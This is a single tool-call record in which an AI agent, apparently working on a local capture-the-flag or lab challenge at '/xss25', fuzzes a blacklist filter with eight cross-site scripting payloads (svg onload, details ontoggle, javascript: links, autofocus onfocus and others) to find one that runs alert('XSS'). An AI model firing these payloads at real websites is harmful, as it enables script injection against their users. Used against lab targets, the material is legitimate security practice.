# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"批量探测 /xss25 黑名单关键词，寻找可执行 alert('XSS') 的向量","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"solution":"{{params(p)}}"},"fuzztag":true,"max-requests":8,"method":"POST","timeout":10,"url":"http://127.0.0.1:33050/xss25","variables":{"p":["\u003csvg onload=alert('XSS')\u003e","\u003cdetails open ontoggle=alert('XSS')\u003e","\u003ca href=javascript:alert('XSS')\u003ex\u003c/a\u003e","\u003cbody onpageshow=alert('XSS')\u003e","\u003cimg src=x onload=alert('XSS')\u003e","\u003csvg\u003e\u003canimate onbegin=alert('XSS')\u003e","\u003cmarquee onstart=alert('XSS')\u003e","\u003cinput autofocus onfocus=alert('XSS')\u003e"]}},"identifier":"xss25_blacklist_probe"}
```

